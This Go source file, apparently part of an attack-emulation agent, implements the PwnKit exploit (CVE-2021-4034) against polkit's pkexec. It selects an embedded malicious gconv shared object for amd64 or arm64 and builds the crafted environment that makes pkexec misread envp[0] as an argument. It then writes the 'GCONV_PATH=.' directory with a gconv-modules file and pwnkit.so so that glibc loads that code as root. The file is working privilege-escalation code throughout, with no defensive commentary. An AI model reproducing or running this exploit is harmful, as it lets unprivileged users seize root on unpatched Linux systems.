package agent

import (
	"fmt"
	"os"
	"path/filepath"
	"runtime"
)

// pwnkitSO selects the embedded gconv module for the current architecture.
func pwnkitSO() []byte {
	switch runtime.GOARCH {
	case "amd64":
		return pwnkitSOAmd64
	case "arm64":
		return pwnkitSOArm64
	default:
		return nil
	}
}

// pwnkitGconvModules is the gconv module mapping that makes glibc load
// GCONV_PATH=./pwnkit.so when converting to/from the PWNKIT charset.
const pwnkitGconvModules = "module UTF-8// PWNKIT// pwnkit 2\n"

// pwnkitEnvOrdered builds the environment passed to pkexec. The first entry is
// deliberately the bare string "pwnkit" (no '='): with argc==0 the vulnerable
// pkexec reads envp[0] as argv[1], which is the core of CVE-2021-4034.
// CHARSET/SHELL select PWNKIT and GCONV_PATH=. makes iconv load our module.
func pwnkitEnvOrdered(cmd string) []string {
	return []string{
		"pwnkit",
		"PATH=GCONV_PATH=.",
		"CHARSET=PWNKIT",
		"SHELL=pwnkit",
		"ATOMIC_PWNKIT_CMD=" + cmd,
		"HOME=/root",
		"LANG=C.UTF-8",
	}
}

// preparePwnKitTree writes the GCONV_PATH=. directory layout under base and
// returns the directory that must be used as the pkexec working directory.
func preparePwnKitTree(base string, so []byte) (string, error) {
	if len(so) == 0 {
		return "", fmt.Errorf("pwnkit: empty gconv module")
	}
	dir := filepath.Join(base, "GCONV_PATH=.")
	if err := os.MkdirAll(dir, 0o700); err != nil {
		return "", err
	}
	if err := os.WriteFile(filepath.Join(dir, "gconv-modules"), []byte(pwnkitGconvModules), 0o600); err != nil {
		return "", err
	}
	if err := os.WriteFile(filepath.Join(dir, "pwnkit.so"), so, 0o700); err != nil {
		return "", err
	}
	return dir, nil
}
